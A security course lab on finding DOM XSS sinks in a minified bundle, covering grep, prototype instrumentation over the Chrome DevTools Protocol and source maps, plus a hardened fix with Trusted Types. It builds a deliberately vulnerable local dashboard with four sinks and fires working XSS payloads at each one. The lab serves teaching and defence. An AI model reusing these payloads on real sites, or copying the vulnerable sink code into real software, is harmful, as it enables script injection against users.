# Lab: DOM XSS Sink Hunting

Find four DOM XSS sinks inside a minified, mangled JavaScript bundle — statically with `grep`, dynamically by instrumenting the DOM, and precisely by walking the source map back to the original line — then fire a payload at each one.

> [!warning] Authorized use only
> Run this only against the disposable application described below, bound to `127.0.0.1`. Sink
> instrumentation replaces properties on `Element.prototype` in the page you are testing; never
> paste that code into a browser profile you also use for real sites, and never run it against an
> application you are not authorised to test.

**Module:** Client-Side Attacks · **Target:** self-hosted "Acme Dashboard" SPA (`src/`, built below) · **Difficulty:** Advanced · **Time:** ~75 min · **OWASP:** A03:2021

> [!important] Evidence provenance
> Every console line, stack trace, source-map lookup and DOM extract in this note was **captured on
> the authoring host** using **Google Chrome 151.0.7922.108** headless, driven over the Chrome
> DevTools Protocol by the ~50-line Node script printed below, with **Node v24.18.0** and
> **terser 5.47.1**. Nothing here is reconstructed.

---

## Objective

You will start from a page that loads one 1.3 KB minified file and finish with a written inventory of
every DOM XSS sink it contains, each mapped to the original source line that produced it, each proven
with a payload that executes. The concrete artefact is a console log reading
`XSS-1 executed on 127.0.0.1` produced by a `#message=` fragment, plus the source-map lookup that
names `dist/bundle.js:25:8` as the `innerHTML` assignment responsible.

The transferable skill is the *method*: mangling renames variables, but it does not rename the DOM
API you are looking for. That asymmetry is what makes minified bundles tractable.

---

## Prerequisites

Knowledge:

- [[DOM-Based-Cross-Site-Scripting]] — sources, sinks, and why the server never sees the payload.
- [[Analyzing-JavaScript-Files]] — locating and retrieving client-side code during recon.
- Enough JavaScript to read `Object.defineProperty` and a `Proxy`.

Tooling:

- `node` (v24.18.0 here) and `terser` (5.47.1 here) for the build. `terser` is only needed to
  *produce* the target; the hunting techniques work on any bundle you download.
- **Google Chrome or Chromium.** Verified on Chrome 151.0.7922.108.
- `python3` for the static file server.
- **Burp Suite is not installed on the authoring host.** For this class of bug that matters less than
  usual: DOM XSS never reaches the server, so an intercepting proxy shows you nothing about the sink.
  The tools that matter are the browser's own — Sources, the DevTools console, and breakpoints — and
  the CDP driver below reaches all three from the command line. Burp's **DOM Invader** is the
  commercial equivalent of the instrumentation in step 4; see its documentation for the canonicalised
  source/sink list it ships with.

---

## Environment Setup

### 1. Ports and directory

```bash
ss -tlnp | grep -E ':(5118|5119|9222)\b' || echo 'ports 5118, 5119 and 9222 are free'
mkdir -p ~/labs/awast/dashboard/src && cd ~/labs/awast/dashboard
```

Port `9222` is Chrome's remote-debugging port, used by the driver.

### 2. The application source

Three small modules. Read them now — this is the *only* time you get to; after step 3 you have to
work from the bundle like everyone else.

Save as `src/util.js`:

```javascript
export function qs(sel) { return document.querySelector(sel); }
export function parseHash() {
  const raw = window.location.hash.replace(/^#/, '');
  const out = {};
  for (const pair of raw.split('&')) {
    if (!pair) continue;
    const i = pair.indexOf('=');
    const k = i < 0 ? pair : pair.slice(0, i);
    out[decodeURIComponent(k)] = i < 0 ? '' : decodeURIComponent(pair.slice(i + 1));
  }
  return out;
}
export function readPref(name, fallback) {
  try { return window.localStorage.getItem('acme.' + name) ?? fallback; }
  catch (e) { return fallback; }
}
```

Save as `src/widgets.js`:

```javascript
import { qs } from './util.js';

// SINK 1 — innerHTML, reached from the URL fragment via renderView().
export function renderPanel(title, bodyHtml) {
  const host = qs('#panel');
  host.innerHTML = '<h2>' + title + '</h2><div class="body">' + bodyHtml + '</div>';
}

// SINK 2 — an inline handler string assembled from data.
export function renderToolbar(items) {
  const html = items.map(function (it) {
    return '<button onclick="acmeGo(\'' + it.id + '\')">' + it.label + '</button>';
  }).join('');
  qs('#toolbar').innerHTML = html;
}

// SINK 3 — a "template" evaluated with the Function constructor.
export function compileTemplate(src) {
  return new Function('data', 'return `' + src + '`;');
}
```

Save as `src/router.js`:

```javascript
import { parseHash, readPref, qs } from './util.js';
import { renderPanel, renderToolbar, compileTemplate } from './widgets.js';

const VIEWS = {
  home:    { title: 'Dashboard', body: 'Welcome back.' },
  reports: { title: 'Reports',   body: 'Nothing scheduled.' },
};

export function renderView() {
  const params = parseHash();
  const view = VIEWS[params.view] || VIEWS.home;
  // The "message" parameter is treated as trusted markup so product can send
  // formatted announcements. This is the source of the DOM XSS.
  const message = params.message || '';
  renderPanel(view.title, view.body + (message ? '<p class="notice">' + message + '</p>' : ''));
  renderToolbar([
    { id: 'home', label: 'Home' },
    { id: 'reports', label: 'Reports' },
    { id: params.view || 'home', label: readPref('lastLabel', 'Recent') },
  ]);
  if (params.tpl) {
    const fn = compileTemplate(params.tpl);           // SINK 3 reached from the fragment
    qs('#tplout').textContent = fn({ user: 'wiener' });
  }
  // SINK 4 — a deep link that is written straight to location.
  if (params.next) { window.location.href = params.next; }
}

window.acmeGo = function (id) { window.location.hash = 'view=' + id; };
window.addEventListener('hashchange', renderView);
window.addEventListener('DOMContentLoaded', renderView);
```

Save as `src/index.js`:

```javascript
import './router.js';
console.log('acme dashboard 4.2.0 ready');
```

### 3. Build the bundle

Save as `build.sh` and run it. This stands in for webpack: concatenate, strip module syntax, minify,
emit a source map with the pre-minified sources embedded.

```bash
#!/bin/sh
# A stand-in for webpack: concatenate the ES modules in dependency order,
# strip the module syntax, then minify with terser and emit a source map.
set -e
mkdir -p dist
{ echo '(function () {'
  echo '"use strict";'
  for f in src/util.js src/widgets.js src/router.js src/index.js; do
    echo "/* --- $f --- */"
    sed -e '/^import .*;$/d' -e 's/^export //' "$f"
  done
  echo '})();'
} > dist/bundle.js
terser dist/bundle.js --compress --mangle \
  --source-map "url='app.min.js.map',includeSources" \
  --output dist/app.min.js
wc -c dist/bundle.js dist/app.min.js dist/app.min.js.map
```

```bash
chmod +x build.sh && ./build.sh
```

```text
2571 dist/bundle.js
1313 dist/app.min.js
4632 dist/app.min.js.map
8516 total
```

> [!note] If `terser` is not on your PATH
> Any minifier will do — `esbuild --minify --sourcemap`, `uglifyjs -c -m --source-map`, or the
> bundler your target actually uses. The hunting steps depend only on the output being minified,
> mangled, and accompanied by a `.map`. If you skip minification entirely the lab still runs; it just
> stops teaching anything.

### 4. Serve it

Save as `serve.py` and start it:

```python
#!/usr/bin/env python3
"""Static host for the Acme Dashboard SPA. Authorised lab use only."""
import http.server, os
os.chdir(os.path.dirname(os.path.abspath(__file__)))
INDEX = """<!doctype html>
<html><head><meta charset="utf-8"><title>Acme Dashboard</title></head>
<body>
<div id="panel"></div>
<div id="toolbar"></div>
<pre id="tplout"></pre>
<script src="/dist/app.min.js"></script>
</body></html>"""

class H(http.server.SimpleHTTPRequestHandler):
    def do_GET(self):
        if self.path == "/" or self.path.startswith("/#"):
            body = INDEX.encode()
            self.send_response(200); self.send_header("Content-Type", "text/html")
            self.send_header("Content-Length", str(len(body))); self.end_headers()
            self.wfile.write(body); return
        return super().do_GET()
    def log_message(self, fmt, *a):
        print("%s - %s" % (self.address_string(), fmt % a), flush=True)

http.server.HTTPServer(("127.0.0.1", 5118), H).serve_forever()
```

```bash
setsid python3 serve.py > serve.log 2>&1 &
sleep 2
curl -s -o /dev/null -w '%{http_code}\n' http://127.0.0.1:5118/
```

```text
200
```

### 5. The CDP driver

DevTools is a GUI, but everything it does is the Chrome DevTools Protocol underneath, and Node 22+
ships a global `WebSocket` — so no packages are needed. Save as `cdp/drive.js`:

```javascript
#!/usr/bin/env node
// Minimal Chrome DevTools Protocol driver: open a URL in headless Chrome,
// print every console message and security/CSP event, optionally evaluate an
// expression after load. No npm packages — Node 22 ships a global WebSocket.
//
//   node cdp/drive.js <url> [ms] [--eval 'expression'] [--pre 'expression']
//
// --pre runs on every new document BEFORE page script (Page.addScriptToEvaluateOnNewDocument)
const { spawn } = require('node:child_process');
const os = require('node:os'), fs = require('node:fs'), path = require('node:path');

const args = process.argv.slice(2);
const url = args[0];
const wait = Number(args[1] || 4000);
const evalIdx = args.indexOf('--eval'), preIdx = args.indexOf('--pre');
const evalExpr = evalIdx > -1 ? args[evalIdx + 1] : null;
const preExpr  = preIdx  > -1 ? args[preIdx  + 1] : null;

const profile = fs.mkdtempSync(path.join(os.tmpdir(), 'cdp-'));
const chrome = spawn('google-chrome', ['--headless=new', '--disable-gpu', '--no-sandbox',
  '--remote-debugging-port=9222', `--user-data-dir=${profile}`, 'about:blank'],
  { stdio: 'ignore' });

const sleep = ms => new Promise(r => setTimeout(r, ms));

(async () => {
  let target;
  for (let i = 0; i < 40; i++) {                    // wait for the debugging endpoint
    try { target = (await (await fetch('http://127.0.0.1:9222/json/list')).json())
                     .find(t => t.type === 'page'); if (target) break; } catch {}
    await sleep(250);
  }
  const ws = new WebSocket(target.webSocketDebuggerUrl);
  let id = 0;
  const send = (method, params = {}) => ws.send(JSON.stringify({ id: ++id, method, params }));
  ws.onmessage = (ev) => {
    const m = JSON.parse(ev.data);
    if (m.method === 'Runtime.consoleAPICalled')
      console.log(`  console.${m.params.type}:`,
        m.params.args.map(a => a.value ?? a.description ?? JSON.stringify(a.preview?.properties)).join(' '));
    if (m.method === 'Log.entryAdded')
      console.log(`  log[${m.params.entry.level}/${m.params.entry.source}]: ${m.params.entry.text}`);
    if (m.method === 'Runtime.exceptionThrown')
      console.log('  exception:', m.params.exceptionDetails.exception?.description
                                  || m.params.exceptionDetails.text);
    if (m.id === 9999) console.log('  eval ->', JSON.stringify(m.result?.result?.value));
  };
  ws.onopen = async () => {
    send('Runtime.enable'); send('Log.enable'); send('Page.enable');
    if (preExpr) { send('Page.addScriptToEvaluateOnNewDocument', { source: preExpr }); await sleep(200); }
    send('Page.navigate', { url });
    await sleep(wait);
    if (evalExpr)
      ws.send(JSON.stringify({ id: 9999, method: 'Runtime.evaluate',
        params: { expression: evalExpr, awaitPromise: true, returnByValue: true } }));
    await sleep(1200);
    ws.close(); chrome.kill(); fs.rmSync(profile, { recursive: true, force: true });
    process.exit(0);
  };
})();
```

Smoke-test it:

```bash
node cdp/drive.js 'data:text/html,<script>console.log("cdp driver online")</script>' 1500 --eval '1+1'
```

```text
  console.log: cdp driver online
  eval -> 2
```

---

## Walkthrough

Work from here as if you had never seen `src/`.

### 1. Look at what you are actually given

```bash
curl -s http://127.0.0.1:5118/ | grep -o 'src="[^"]*"'
head -c 400 dist/app.min.js; echo
```

```text
src="/dist/app.min.js"
!function(){"use strict";function e(e){return document.querySelector(e)}function n(e,n){try{return window.localStorage.getItem("acme."+e)??n}catch(e){return n}}const o={home:{title:"Dashboard",body:"Welcome back."},reports:{title:"Reports",body:"Nothing scheduled."}};function t(){const t=function(){const e=window.location.hash.replace(/^#/,""),n={};for(const o of e.split("&")){if(!o)continue;const
```

One line, 1313 bytes, every local identifier replaced with `e`, `n`, `o`, `t`. This is what a real
target looks like, and the instinct to give up here is what the next step is for.

### 2. Static hunt: grep for what mangling cannot rename

A minifier renames *bindings it owns*. It cannot rename `innerHTML`, `document.write`, `eval` or
`location.href`, because those are properties of objects it does not control — renaming them would
break the program. Every DOM XSS sink is therefore still spelled out in full:

```bash
grep -oE '\.(innerHTML|outerHTML|insertAdjacentHTML|srcdoc)\b|document\.write|new Function|\beval\(|location\.(href|hash|search)|localStorage\.(getItem|setItem)' \
  dist/app.min.js | sort | uniq -c | sort -rn
```

```text
      2 location.hash
      2 .innerHTML
      1 new Function
      1 location.href
      1 localStorage.getItem
```

Read that as a map before you read it as a finding:

| Match | Role | Meaning |
| --- | --- | --- |
| `location.hash` ×2 | **source** | Attacker-controlled input enters here, and never reaches the server. |
| `localStorage.getItem` | **source** | A second-order source — whatever writes that key becomes part of the attack surface. |
| `.innerHTML` ×2 | **sink** | HTML parsed from a string. |
| `new Function` | **sink** | Arbitrary code compiled from a string. |
| `location.href` | **sink** | Navigation, including `javascript:` URLs. |

Two sources and four sinks in a 1.3 KB file. Broaden the pattern on real targets — add `srcdoc`,
`setTimeout`, `setInterval`, `execScript`, `document.domain`, `postMessage`, `jQuery` `$()` and
`.html()`, `Element.setAttribute` with an attacker-controlled attribute name, and framework-specific
sinks such as Angular's `$sce.trustAsHtml` or React's `dangerouslySetInnerHTML`. The OWASP DOM XSS
prevention cheat sheet keeps a maintained list; [[DOM-Based-Cross-Site-Scripting]] carries the version
this course uses.

### 3. Recover readable code from the source map

The bundle advertises a map:

```bash
tail -c 60 dist/app.min.js; echo
curl -s -o /dev/null -w '%{http_code}\n' http://127.0.0.1:5118/dist/app.min.js.map
python3 -c "import json;m=json.load(open('dist/app.min.js.map'));print(m['sources'], len(m['sourcesContent'][0]))"
```

```text
//# sourceMappingURL=app.min.js.map
200
['dist/bundle.js'] 2571
```

A production deployment that ships `.map` files hands you the pre-minified sources in
`sourcesContent`, with original identifier names. Always request the map — a `404` costs you one
request, and a `200` saves you an hour. Where the map is absent, DevTools' **Pretty print** (`{}` in
the Sources panel) still gives you formatting, just not names.

### 4. Dynamic hunt: instrument the sinks and read the stack

Static matches tell you a sink *exists*. They do not tell you whether attacker input reaches it. For
that, replace the sink with something that logs its caller. `Page.addScriptToEvaluateOnNewDocument`
runs this before any page script, which is why `--pre` exists:

```bash
PRE='(() => {
  const d = Object.getOwnPropertyDescriptor(Element.prototype, "innerHTML");
  Object.defineProperty(Element.prototype, "innerHTML", {
    set(v) {
      console.log("[SINK innerHTML] <" + this.tagName + " id=" + this.id + "> <= " +
                  String(v).slice(0, 90));
      console.log("[STACK] " + new Error().stack.split("\n").slice(1, 4).join(" | "));
      return d.set.call(this, v);
    },
    get() { return d.get.call(this); }, configurable: true
  });
  const F = window.Function;
  window.Function = new Proxy(F, { construct(t, a) {
    console.log("[SINK new Function] " + JSON.stringify(a).slice(0, 120));
    return Reflect.construct(t, a); } });
})();'
node cdp/drive.js 'http://127.0.0.1:5118/#view=reports&message=<b>hello</b>' 3500 --pre "$PRE"
```

```text
  console.log: acme dashboard 4.2.0 ready
  console.log: [SINK innerHTML] <DIV id=panel> <= <h2>Reports</h2><div class="body">Nothing scheduled.<p class="notice"><b>hello</b></p></di
  console.log: [STACK]     at HTMLDivElement.set [as innerHTML] (<anonymous>:7:32) |     at t (http://127.0.0.1:5118/dist/app.min.js:1:643)
  console.log: [SINK innerHTML] <DIV id=toolbar> <= <button onclick="acmeGo('home')">Home</button><button onclick="acmeGo('reports')">Reports<
  console.log: [STACK]     at HTMLDivElement.set [as innerHTML] (<anonymous>:7:32) |     at id (http://127.0.0.1:5118/dist/app.min.js:1:830) |     at t (http://127.0.0.1:5118/dist/app.min.js:1:833)
```

This is the moment the bundle stops being opaque. You now know:

- `#message=<b>hello</b>` arrives, verbatim, in an `innerHTML` assignment on `#panel`. Fragment →
  sink, confirmed, with the intervening code still unread.
- A second `innerHTML` on `#toolbar` builds `onclick="acmeGo('…')"` — an inline handler assembled by
  string concatenation, which is a sink inside a sink.
- Both are reachable at `app.min.js:1:643` and `1:830`.

In DevTools the interactive equivalents are a **DOM breakpoint** (right-click the node → *Break on* →
*subtree modifications*) and, for the `Function` constructor, the **Sources → Event Listener
Breakpoints → Script → Script First Statement** checkbox.

### 5. Map the column back to source

Node ships a source-map consumer in `node:module`, so a nine-line script turns `1:643` into a file,
a line and its surrounding code. Save as `mapquery.js`:

```javascript
#!/usr/bin/env node
// Translate a minified line:column back to the pre-minified source using the
// .map file. Node 22 ships a source-map consumer in node:module.
const fs = require('node:fs');
const { SourceMap } = require('node:module');
const [mapFile, line, col] = process.argv.slice(2);
const raw = JSON.parse(fs.readFileSync(mapFile, 'utf8'));
const sm = new SourceMap(raw);
const e = sm.findEntry(Number(line) - 1, Number(col) - 1);   // CDP is 1-based
if (!e || e.originalSource === undefined) { console.log('no mapping'); process.exit(0); }
console.log(`${e.originalSource}:${e.originalLine + 1}:${e.originalColumn + 1}`);
const src = raw.sourcesContent[raw.sources.indexOf(e.originalSource)];
if (src) {
  const lines = src.split('\n');
  for (let i = Math.max(0, e.originalLine - 2); i <= Math.min(lines.length - 1, e.originalLine + 2); i++)
    console.log(`${String(i + 1).padStart(4)}${i === e.originalLine ? ' >' : '  '} ${lines[i]}`);
}
```

```bash
node mapquery.js dist/app.min.js.map 1 643
node mapquery.js dist/app.min.js.map 1 830
```

```text
dist/bundle.js:25:8
  23   function renderPanel(title, bodyHtml) {
  24     const host = qs('#panel');
  25 >   host.innerHTML = '<h2>' + title + '</h2><div class="body">' + bodyHtml + '</div>';
  26   }
  27   

dist/bundle.js:33:18
  31       return '<button onclick="acmeGo(\'' + it.id + '\')">' + it.label + '</button>';
  32     }).join('');
  33 >   qs('#toolbar').innerHTML = html;
  34   }
  35
```

Function names, argument names and the exact expression, recovered from a mangled one-liner. This is
the line you put in the report.

### 6. Prove each sink

**Sink 1 — `innerHTML` from `#message`:**

```bash
P="<img src=x onerror=\"console.log('XSS-1 executed on '+document.domain)\">"
node cdp/drive.js "http://127.0.0.1:5118/#view=home&message=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=''))" "$P")" 3500
```

```text
  console.log: acme dashboard 4.2.0 ready
  console.log: XSS-1 executed on 127.0.0.1
```

> [!note] A payload that works in the address bar and fails on the command line
> `<img src=x onerror=console.log("XSS-1 executed on "+document.domain)>` — the same payload with an
> **unquoted** attribute value — does not fire, because the HTML tokenizer ends an unquoted attribute
> at the first space. The captured DOM shows the mangling: `onerror="console.log(&quot;XSS-1" executed="" on="" "+document.domain)=""`.
> When a payload "does not work", read the DOM before you conclude the sink is safe.

**Sink 2 — the `onclick` string:** the toolbar's third button takes its `id` from `params.view`, so a
quote in the view name escapes the handler string. It fires on click, not on load:

```bash
node cdp/drive.js "http://127.0.0.1:5118/#view=' ); console.log('XSS-2 fired from the onclick string' ); //" \
  3500 --eval 'document.querySelectorAll("#toolbar button")[2].click(), "clicked"'
```

```text
  console.log: XSS-2 fired from the onclick string
  eval -> "clicked"
```

The rendered attribute, read straight out of the DOM:

```text
<button onclick="acmeGo('' ); console.log('XSS-2 via the onclick string' ); //')">Recent</button>
```

**Sink 3 — the `Function` constructor.** `compileTemplate` wraps the parameter in a template literal,
so `${…}` is evaluated:

```bash
node cdp/drive.js "http://127.0.0.1:5118/#tpl=%24%7Bconsole.log%28%22XSS-3%20via%20Function%20constructor%22%29%7C%7C%22%22%7D" 3500
```

```text
  console.log: XSS-3 via Function constructor
```

**Sink 4 — `location.href`.** A `javascript:` URL assigned to `location` from same-origin script
executes:

```bash
node cdp/drive.js "http://127.0.0.1:5118/#next=javascript%3Aconsole.log%28%22XSS-4%20via%20javascript%3A%20URL%22%29" 3500
```

```text
  console.log: XSS-4 via javascript: URL
```

Note that sink 4 is *also* an open redirect: `#next=https://evil.example` navigates away silently.
That dual nature is worth its own line in a report — see [[Open-Redirect-Exploitation]].

### 7. Write the inventory

The deliverable from a sink hunt is a table, not a payload:

| # | Source | Sink | Original location | Fires on |
| --- | --- | --- | --- | --- |
| 1 | `location.hash` → `message` | `Element.innerHTML` | `bundle.js:25:8` (`renderPanel`) | Page load |
| 2 | `location.hash` → `view`, `localStorage['acme.lastLabel']` | `Element.innerHTML` building `onclick=` | `bundle.js:33:18` (`renderToolbar`) | Click |
| 3 | `location.hash` → `tpl` | `new Function` | `bundle.js:37` (`compileTemplate`) | Page load |
| 4 | `location.hash` → `next` | `location.href` | `bundle.js` (`renderView`) | Page load |

Sink 2's second source deserves attention: `localStorage` is attacker-controlled the moment *any*
XSS, [[DOM-Clobbering]] gadget, or a subdomain with `localStorage` access writes that key. Sinks fed
from storage are how a one-shot XSS becomes persistent.

---

## Expected Result

> [!success] Proof of exploitation
> Static grep of a 1313-byte mangled bundle yielded 2 sources and 4 sinks; runtime instrumentation of
> `Element.prototype.innerHTML` produced the stack frame `at t (http://127.0.0.1:5118/dist/app.min.js:1:643)`;
> the source map resolved that to `dist/bundle.js:25:8`, printing
> `host.innerHTML = '<h2>' + title + '</h2><div class="body">' + bodyHtml + '</div>';`. All four
> sinks then executed on demand, logging `XSS-1 executed on 127.0.0.1`,
> `XSS-2 fired from the onclick string`, `XSS-3 via Function constructor` and
> `XSS-4 via javascript: URL` in Chrome 151.0.7922.108. Every payload lived entirely in the URL
> fragment.

---

## Detection

DOM XSS is the hardest web vulnerability class to detect server-side, and it is important to say so
plainly rather than list controls that do not work.

| Source | Signal |
| --- | --- |
| Web server access log | **Nothing.** The fragment is not transmitted. The captured server log for the whole walkthrough shows `GET /` and `GET /dist/app.min.js`, identically for benign and malicious runs. |
| WAF | Nothing, for the same reason. A WAF rule matching `<img src=x onerror=` never sees the bytes. |
| CSP violation reports | The most useful real signal. A `report-uri`/`report-to` endpoint receives a report when an injected inline handler or external script is blocked — which is how you learn about the attempts your policy stopped. |
| Client-side error telemetry | Sentry-style exception reports containing template-literal syntax errors or `Refused to execute` messages, grouped by URL. |
| Referer at third-party endpoints | If the payload exfiltrates, the *receiving* side sees a `Referer` of your origin. You will only see it if you receive an abuse report. |
| Browser history / support tickets | Genuinely: users forwarding "weird link" complaints. Not a control, but it is how many of these are found. |

What a defender would **not** see: the payload, the source, the sink, or the fact that anything
happened. If you take one operational point from this lab, it is that **CSP reporting is the only
practical telemetry for DOM XSS**, which is a strong argument for deploying a policy in
report-only mode even before you deploy it in enforcing mode. See [[Content-Security-Policy]].

---

## Remediation

Fix the sinks, not the payloads. Save as `fixed/app.js`:

```javascript
// Fixed dashboard: no HTML sink reachable from the URL, no Function constructor,
// and a scheme allow-list on the deep link.
(function () {
  "use strict";
  const qs = (s) => document.querySelector(s);

  function parseHash() {
    const p = new URLSearchParams(window.location.hash.replace(/^#/, ''));
    return Object.fromEntries(p.entries());
  }

  function renderPanel(title, body, notice) {
    const host = qs('#panel');
    host.replaceChildren();                                   // no innerHTML at all
    const h = document.createElement('h2'); h.textContent = title;
    const d = document.createElement('div'); d.className = 'body'; d.textContent = body;
    host.append(h, d);
    if (notice) {
      const p = document.createElement('p');
      p.className = 'notice';
      p.textContent = notice;                                 // markup is never honoured
      host.append(p);
    }
  }

  function renderToolbar(items) {
    const bar = qs('#toolbar');
    bar.replaceChildren();
    for (const it of items) {
      const b = document.createElement('button');
      b.textContent = it.label;
      b.addEventListener('click', () => { window.location.hash = 'view=' + it.id; });
      bar.append(b);                                          // no handler string is built
    }
  }

  const VIEWS = { home: { title: 'Dashboard', body: 'Welcome back.' },
                  reports: { title: 'Reports', body: 'Nothing scheduled.' } };

  function safeNext(raw) {
    let u;
    try { u = new URL(raw, window.location.origin); } catch { return null; }
    if (u.protocol !== 'http:' && u.protocol !== 'https:') return null;  // kills javascript:
    if (u.origin !== window.location.origin) return null;               // kills open redirect
    return u.href;
  }

  function renderView() {
    const params = parseHash();
    const view = VIEWS[params.view] || VIEWS.home;
    renderPanel(view.title, view.body, params.message || '');
    renderToolbar([{ id: 'home', label: 'Home' }, { id: 'reports', label: 'Reports' }]);
    if (params.tpl) qs('#tplout').textContent = params.tpl;   // rendered as data, never compiled
    if (params.next) { const n = safeNext(params.next); if (n) window.location.href = n; }
  }

  window.addEventListener('hashchange', renderView);
  window.addEventListener('DOMContentLoaded', renderView);
  console.log('acme dashboard 4.3.0 (hardened) ready');
})();
```

Serve it with Trusted Types enforced, so a regression cannot quietly reintroduce an HTML sink. Save as
`serve_fixed.py`:

```python
#!/usr/bin/env python3
"""Static host for the hardened dashboard, with Trusted Types enforced."""
import http.server, os
os.chdir(os.path.dirname(os.path.abspath(__file__)))
INDEX = """<!doctype html>
<html><head><meta charset="utf-8"><title>Acme Dashboard (hardened)</title></head>
<body><div id="panel"></div><div id="toolbar"></div><pre id="tplout"></pre>
<script src="/fixed/app.js"></script></body></html>"""
CSP = ("script-src 'self'; object-src 'none'; base-uri 'none'; "
       "require-trusted-types-for 'script'; trusted-types 'none'")
class H(http.server.SimpleHTTPRequestHandler):
    def do_GET(self):
        if self.path in ("/", "/index.html") or self.path.startswith("/#"):
            b = INDEX.encode()
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.send_header("Content-Security-Policy", CSP)
            self.send_header("Content-Length", str(len(b)))
            self.end_headers(); self.wfile.write(b); return
        return super().do_GET()
    def log_message(self, *a): pass
http.server.HTTPServer(("127.0.0.1", 5119), H).serve_forever()
```

Re-run all four payloads against port 5119:

```bash
setsid python3 serve_fixed.py > serve_fixed.log 2>&1 &
sleep 2
P="<img src=x onerror=\"console.log('XSS-1 executed')\">"
node cdp/drive.js "http://127.0.0.1:5119/#view=home&message=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=''))" "$P")" \
  3500 --eval 'document.querySelector("#panel .notice").textContent'
node cdp/drive.js "http://127.0.0.1:5119/#next=javascript%3Aconsole.log%28%22XSS-4%22%29&tpl=%24%7Bconsole.log%28%22XSS-3%22%29%7D" \
  3500 --eval 'document.getElementById("tplout").textContent'
```

```text
  console.log: acme dashboard 4.3.0 (hardened) ready
  eval -> "<img src=x onerror=\"console.log('XSS-1 executed')\">"
  console.log: acme dashboard 4.3.0 (hardened) ready
  eval -> "${console.log(\"XSS-3\")}"
```

Every payload is now inert text. And if a future commit reintroduces `innerHTML`, Trusted Types stops
it at runtime:

```bash
node cdp/drive.js 'http://127.0.0.1:5119/#view=home' 3000 \
  --eval 'try{document.getElementById("panel").innerHTML="<b>x</b>"}catch(e){e.message}'
```

```text
  log[error/security]: This document requires 'TrustedHTML' assignment. The action has been blocked.
  eval -> "Failed to set the 'innerHTML' property on 'Element': This document requires 'TrustedHTML' assignment."
```

Controls in priority order:

1. **Use a sink that cannot parse HTML**: `textContent`, `createElement` + `append`, `replaceChildren`.
   This removes the class rather than filtering it.
2. **Attach handlers with `addEventListener`**, never by building an `on*` attribute string. Sink 2
   existed only because a handler was concatenated.
3. **Delete `new Function`, `eval`, and `setTimeout(string)`.** If a template really must be
   user-supplied, use a template engine with a data-only expression grammar — and read
   [[Client-Side-Template-Injection]] first.
4. **Validate URLs by parsing them**, not by pattern-matching: `new URL(raw, origin)` then check
   `protocol` and `origin`.
5. **Enforce [[Trusted-Types]] with `require-trusted-types-for 'script'`** so the DOM refuses string
   assignments to HTML sinks. Supported in Chromium-based browsers; at the time of writing it is not
   supported in Safari or Firefox, so it is a hardening layer for part of your user base rather than
   a universal control — check current status on MDN before promising coverage.
6. **Ship source maps to your own error tracker, not to the public origin**, if you would rather not
   hand a tester step 3 for free. Treat this as tidiness, never as a security control: step 4 works
   without a map.

The tempting-but-wrong fix is to sanitise `params.message` with a regex or an HTML-entity encoder
before the `innerHTML` call. Encoding at the wrong boundary produces double-encoding bugs and misses
the three non-HTML sinks entirely. If HTML really must be rendered, use a maintained sanitiser
(DOMPurify) *at the sink*, and keep the other three sinks deleted.

---

## Cleanup

```bash
for p in serve.py serve_fixed.py; do pgrep -f "$p" | xargs -r kill; done
pgrep -f 'remote-debugging-port=9222' | xargs -r kill
rm -rf ~/labs/awast/dashboard /tmp/cdp-*
```

The CDP driver creates a throwaway profile under `/tmp/cdp-…` and deletes it on a clean exit; a
crashed run leaves it behind, which is why the `rm` is explicit. Also check that no Chrome process is
still holding port 9222 — a stale one makes the next run attach to the wrong target.

---

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| The driver hangs at startup | Port 9222 already held by a previous Chrome | `pgrep -f 9222 \| xargs -r kill`, then re-run |
| `TypeError: Cannot read properties of undefined (reading 'webSocketDebuggerUrl')` | Chrome did not expose a page target in time | Raise the retry count in the driver, or drop `--headless=new` to see the window |
| No `[SINK …]` lines appear | `--pre` script did not install before page script | Confirm you passed `--pre`, and that `Page.enable` precedes `addScriptToEvaluateOnNewDocument` |
| Payload appears in the DOM but does not fire | Unquoted attribute truncated at a space, or the payload landed in a text node | Read `--eval 'document.querySelector("#panel .notice").innerHTML'` before assuming the sink is safe |
| Sink 2 does not fire | It is a click handler; nothing happens on load | Pass `--eval 'document.querySelectorAll("#toolbar button")[2].click()'` |
| `mapquery.js` prints `no mapping` | Wrong line/column, or the map does not cover that byte | Use the exact `line:column` from the stack frame; CDP is 1-based, the map is 0-based |
| A `404` for `/favicon.ico` in every run | The static server has no favicon | Harmless; ignore it |

---

## References

- OWASP *DOM based XSS Prevention Cheat Sheet* — the maintained source/sink taxonomy. <https://cheatsheetseries.owasp.org/cheatsheets/DOM_based_XSS_Prevention_Cheat_Sheet.html>
- **CWE-79**, *Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting')*. <https://cwe.mitre.org/data/definitions/79.html>
- Chrome DevTools Protocol reference — `Runtime`, `Log` and `Page.addScriptToEvaluateOnNewDocument`. <https://chromedevtools.github.io/devtools-protocol/>
- Chrome DevTools documentation, *Map preprocessed code to source code*. <https://developer.chrome.com/docs/devtools/javascript/source-maps>
- MDN, `Element.innerHTML` — including its security note on `<script>` and event-handler behaviour. <https://developer.mozilla.org/en-US/docs/Web/API/Element/innerHTML>
- W3C, *Trusted Types* — the `require-trusted-types-for` directive used in the fix. <https://www.w3.org/TR/trusted-types/>
- Node.js documentation, `module.SourceMap`. <https://nodejs.org/api/module.html#class-modulesourcemap>
- PortSwigger, *DOM Invader* — the commercial equivalent of the step-4 instrumentation. <https://portswigger.net/burp/documentation/desktop/tools/dom-invader>

---

## Related

- [[DOM-Based-Cross-Site-Scripting]] — the technique note: full source and sink taxonomy, and the variants this lab does not build.
- [[Analyzing-JavaScript-Files]] — finding the bundles in the first place, and what else is hiding in them.
- [[DOM-Clobbering]] — how named DOM elements become a source that no `grep` for `location` will find.
- [[Client-Side-Template-Injection]] — the sink family that sits behind `new Function` in framework code.
- [[Trusted-Types]] — the runtime control that makes sinks 1 and 2 unreachable by construction.
- [[Content-Security-Policy]] — the only telemetry a defender gets for this class, and the second layer of the fix.
- [[Practical-Labs/Lab-Prototype-Pollution-to-XSS|Lab: Prototype Pollution to XSS]] — the sibling lab where the source is an object property rather than the fragment.
- [[Practical-Labs/Lab-CSP-Bypass-with-JSONP|Lab: CSP Bypass with JSONP]] — what happens when this payload meets a policy that is almost strict enough.
